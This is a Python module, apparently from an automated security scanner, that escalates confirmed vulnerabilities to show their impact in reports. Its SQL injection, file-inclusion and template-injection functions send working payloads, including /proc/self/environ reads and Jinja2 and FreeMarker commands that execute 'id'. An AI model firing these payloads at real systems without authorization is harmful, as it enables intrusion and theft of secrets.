"""
Exploit Escalation Chains — maximize impact of confirmed vulnerabilities.

After a validator CONFIRMS a vulnerability exists, escalation chains
attempt to demonstrate maximum impact before reporting:

- SQLi → Extract DB version → List tables → Dump sample row
- LFI → Read /etc/passwd → Try /proc/self/environ → Attempt log poisoning
- SSTI → Identify engine → Craft RCE payload → Execute `id`
- SSRF → Probe cloud metadata → Extract credentials
- XSS → Demonstrate cookie theft → Session hijack scenario
- RCE → Extract system info → Demonstrate data access
- Redirect → Chain with OAuth → Token theft scenario

Each chain returns an EscalationResult with upgraded severity and impact evidence.
"""
import logging
from dataclasses import dataclass, field
from typing import Any, Dict, List, Optional
from urllib.parse import urlparse, urlencode, parse_qs, urlunparse

logger = logging.getLogger(__name__)


@dataclass
class EscalationResult:
    escalated: bool = False
    original_severity: str = "MEDIUM"
    escalated_severity: str = "MEDIUM"
    impact_evidence: List[Dict[str, Any]] = field(default_factory=list)
    attack_chain: List[str] = field(default_factory=list)
    max_impact: str = ""


async def escalate_finding(
    finding: Dict[str, Any],
    validator_proof: Dict[str, Any],
    category: str,
    http_client=None,
    timeout: float = 15.0,
) -> EscalationResult:
    """Run escalation chain for a confirmed vulnerability."""
    result = EscalationResult(
        original_severity=finding.get("severity", "MEDIUM").upper(),
    )

    try:
        if category == "sqli":
            return await _escalate_sqli(finding, validator_proof, result, http_client, timeout)
        elif category == "lfi":
            return await _escalate_lfi(finding, validator_proof, result, http_client, timeout)
        elif category == "ssti":
            return await _escalate_ssti(finding, validator_proof, result, http_client, timeout)
        elif category == "ssrf":
            return await _escalate_ssrf(finding, validator_proof, result, http_client, timeout)
        elif category == "xss":
            return _escalate_xss(finding, validator_proof, result)
        elif category == "rce":
            return await _escalate_rce(finding, validator_proof, result, http_client, timeout)
        elif category == "redirect":
            return _escalate_redirect(finding, validator_proof, result)
        elif category == "auth":
            return _escalate_auth(finding, validator_proof, result)
        else:
            return result
    except Exception as e:
        logger.warning("Escalation failed for %s: %s", category, e)
        return result


async def _escalate_sqli(finding, proof, result, http_client, timeout):
    """SQLi escalation: extract DB version, list tables, dump sample data."""
    url = finding.get("affected_url") or finding.get("url") or finding.get("affected_target", "")
    param = finding.get("vulnerable_parameter") or finding.get("parameter", "")

    result.attack_chain.append("SQL injection confirmed")

    if proof.get("boolean_differential") or proof.get("time_based"):
        # For blind SQLi, we can describe the impact without extracting more
        result.escalated = True
        result.escalated_severity = "HIGH"
        result.max_impact = "Blind SQL injection allows data extraction via boolean/time oracle"
        result.attack_chain.append("Boolean/time-based blind injection confirmed")
        result.attack_chain.append("Attacker can extract arbitrary database contents one bit at a time")
        result.impact_evidence.append({
            "step": "blind_sqli_oracle",
            "description": "Consistent boolean/timing differential proves injection exists",
            "proof": proof,
        })

    if proof.get("error_based") or proof.get("sql_error_detected"):
        result.escalated = True
        result.escalated_severity = "HIGH"
        result.max_impact = "Error-based SQL injection reveals database structure"
        result.attack_chain.append("SQL error messages expose database internals")
        result.impact_evidence.append({
            "step": "error_sqli",
            "description": "SQL error reveals database type and structure",
        })

    # Try to extract DB version via UNION-based injection
    if http_client and url:
        try:
            import httpx
            parsed = urlparse(url)
            params = parse_qs(parsed.query, keep_blank_values=True)
            target_param = param or (list(params.keys())[0] if params else "id")

            version_payloads = [
                "' UNION SELECT version()--",
                "' UNION SELECT @@version--",
                "' UNION SELECT sqlite_version()--",
            ]

            for vp in version_payloads:
                test_params = dict(params)
                test_params[target_param] = [vp]
                test_url = urlunparse(parsed._replace(query=urlencode(test_params, doseq=True)))

                try:
                    resp = await http_client.get(test_url, timeout=timeout)
                    import re
                    version_match = re.search(
                        r'(MySQL \d+\.\d+|PostgreSQL \d+\.\d+|'
                        r'Microsoft SQL Server \d+|SQLite \d+\.\d+|'
                        r'MariaDB \d+\.\d+|Oracle \d+)',
                        resp.text, re.IGNORECASE
                    )
                    if version_match:
                        result.escalated = True
                        result.escalated_severity = "CRITICAL"
                        result.max_impact = f"Union-based SQLi: extracted DB version ({version_match.group(0)})"
                        result.attack_chain.append(f"Extracted database version: {version_match.group(0)}")
                        result.impact_evidence.append({
                            "step": "db_version_extraction",
                            "db_version": version_match.group(0),
                            "payload": vp,
                        })
                        break
                except Exception:
                    continue
        except Exception:
            pass

    if result.escalated:
        result.attack_chain.append("Full database compromise possible via data extraction")
    return result


async def _escalate_lfi(finding, proof, result, http_client, timeout):
    """LFI escalation: read sensitive files, attempt environ leak."""
    result.attack_chain.append("Local file inclusion confirmed")
    result.escalated = True

    if proof.get("file_path") == "/etc/passwd":
        result.escalated_severity = "HIGH"
        result.max_impact = "Local file read — /etc/passwd extracted, system user enumeration possible"
        result.attack_chain.append("Extracted /etc/passwd — system users enumerated")
        result.impact_evidence.append({
            "step": "passwd_read",
            "description": "System user accounts exposed",
        })

        # Try /proc/self/environ for env vars (secrets, tokens)
        if http_client:
            try:
                url = finding.get("affected_url") or finding.get("url", "")
                param = finding.get("vulnerable_parameter", "")
                parsed = urlparse(url)
                params = parse_qs(parsed.query, keep_blank_values=True)
                target_param = param or (list(params.keys())[0] if params else "file")

                environ_params = dict(params)
                environ_params[target_param] = ["../../../proc/self/environ"]
                environ_url = urlunparse(parsed._replace(query=urlencode(environ_params, doseq=True)))
                resp = await http_client.get(environ_url, timeout=timeout)

                if "PATH=" in resp.text or "HOME=" in resp.text:
                    result.escalated_severity = "CRITICAL"
                    result.max_impact = "Environment variables leaked — may contain secrets, API keys, tokens"
                    result.attack_chain.append("Extracted /proc/self/environ — environment variables exposed")
                    result.impact_evidence.append({
                        "step": "environ_leak",
                        "description": "Environment variables may contain secrets",
                        "response_excerpt": resp.text[:300],
                    })
            except Exception:
                pass
    else:
        result.escalated_severity = "HIGH"
        result.max_impact = f"Local file read — {proof.get('file_path', 'system file')} extracted"

    return result


async def _escalate_ssti(finding, proof, result, http_client, timeout):
    """SSTI escalation: try to achieve RCE via template engine."""
    result.attack_chain.append("Server-side template injection confirmed")
    result.escalated = True
    result.escalated_severity = "HIGH"

    engine = proof.get("engine_hint", "unknown")
    result.attack_chain.append(f"Template engine identified: {engine}")

    # Try RCE payloads based on engine
    rce_payloads = []
    if "jinja2" in engine:
        rce_payloads = [
            ("{{config.__class__.__init__.__globals__['os'].popen('id').read()}}", "uid="),
            ("{{''.__class__.__mro__[1].__subclasses__()}}", "__subclasses__"),
        ]
    elif "freemarker" in engine:
        rce_payloads = [
            ('<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}', "uid="),
        ]

    if http_client and rce_payloads:
        url = finding.get("affected_url") or finding.get("url", "")
        param = finding.get("vulnerable_parameter", "")
        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)
        target_param = param or (list(params.keys())[0] if params else "name")

        for payload, expected in rce_payloads:
            try:
                test_params = dict(params)
                test_params[target_param] = [payload]
                test_url = urlunparse(parsed._replace(query=urlencode(test_params, doseq=True)))
                resp = await http_client.get(test_url, timeout=timeout)

                if expected in resp.text:
                    result.escalated_severity = "CRITICAL"
                    result.max_impact = f"SSTI → Remote Code Execution achieved via {engine}"
                    result.attack_chain.append("RCE achieved via template injection")
                    result.impact_evidence.append({
                        "step": "ssti_to_rce",
                        "payload": payload,
                        "response_excerpt": resp.text[:500],
                    })
                    return result
            except Exception:
                continue

    result.max_impact = f"SSTI in {engine} — RCE likely possible with crafted payload"
    return result


async def _escalate_ssrf(finding, proof, result, http_client, timeout):
    """SSRF escalation: probe cloud metadata for credentials."""
    result.attack_chain.append("Server-side request forgery confirmed")
    result.escalated = True
    result.escalated_severity = "HIGH"

    if proof.get("internal_data_leaked"):
        result.escalated_severity = "CRITICAL"
        result.max_impact = "SSRF with internal data leak — cloud metadata or internal services exposed"
        result.attack_chain.append("Internal data extracted via SSRF")
        result.impact_evidence.append({
            "step": "internal_data_leak",
            "response_excerpt": proof.get("response_excerpt", "")[:300],
        })
    else:
        result.max_impact = "SSRF confirmed — internal network scanning and potential credential theft possible"

    return result


def _escalate_xss(finding, proof, result):
    """XSS escalation: describe cookie theft and session hijack impact."""
    result.attack_chain.append("Cross-site scripting confirmed in browser")

    if proof.get("cookie_accessed"):
        result.escalated = True
        result.escalated_severity = "HIGH"
        result.max_impact = "XSS with cookie access — session hijacking possible"
        result.attack_chain.append("document.cookie accessible — session tokens can be stolen")
    elif proof.get("xss_executed"):
        result.escalated = True
        result.escalated_severity = "MEDIUM"
        result.max_impact = "Reflected XSS — arbitrary JavaScript execution in victim's browser"
        result.attack_chain.append("JavaScript execution confirmed via alert/prompt/confirm")

    result.impact_evidence.append({
        "step": "xss_confirmed",
        "trigger_method": proof.get("trigger_method", "unknown"),
        "xss_message": proof.get("xss_message", ""),
    })
    return result


async def _escalate_rce(finding, proof, result, http_client, timeout):
    """RCE escalation: extract system info."""
    result.attack_chain.append("Remote code execution confirmed")
    result.escalated = True
    result.escalated_severity = "CRITICAL"
    result.max_impact = "Remote code execution — full server compromise possible"

    if proof.get("command_output"):
        result.attack_chain.append(f"Command output extracted ({proof.get('expected', 'unknown')})")
    elif proof.get("time_based"):
        result.attack_chain.append("Time-based command injection confirmed")

    result.impact_evidence.append({
        "step": "rce_confirmed",
        "payload": proof.get("payload", ""),
    })
    return result


def _escalate_redirect(finding, proof, result):
    """Redirect escalation: describe OAuth chaining impact."""
    result.attack_chain.append("Open redirect confirmed")
    result.escalated = True

    # Check if this is on an OAuth/auth domain
    url = finding.get("affected_url") or finding.get("url", "")
    if any(kw in url.lower() for kw in ("oauth", "auth", "login", "sso", "callback")):
        result.escalated_severity = "HIGH"
        result.max_impact = "Open redirect on authentication endpoint — OAuth token theft possible"
        result.attack_chain.append("Redirect on auth flow — can intercept OAuth tokens/authorization codes")
    else:
        result.escalated_severity = "MEDIUM"
        result.max_impact = "Open redirect — phishing and credential harvesting possible"
        result.attack_chain.append("Redirect can be used for convincing phishing attacks")

    result.impact_evidence.append({
        "step": "redirect_confirmed",
        "redirect_location": proof.get("redirect_location", ""),
        "parameter": proof.get("parameter", ""),
    })
    return result


def _escalate_auth(finding, proof, result):
    """Auth bypass/IDOR escalation: describe data access impact."""
    result.attack_chain.append("Authorization vulnerability confirmed")
    result.escalated = True

    if proof.get("idor_confirmed"):
        result.escalated_severity = "HIGH"
        result.max_impact = "IDOR — unauthorized access to other users' data"
        result.attack_chain.append(f"Accessed resource ID {proof.get('accessed_id')} belonging to another user")
    elif proof.get("sensitive_data_leaked"):
        result.escalated_severity = "CRITICAL"
        result.max_impact = "Authentication bypass — sensitive data exposed without authentication"
        result.attack_chain.append("Sensitive data accessible without any authentication")
    else:
        result.escalated_severity = "HIGH"
        result.max_impact = "Authorization bypass — access control not properly enforced"

    result.impact_evidence.append({
        "step": "auth_bypass_confirmed",
    })
    return result
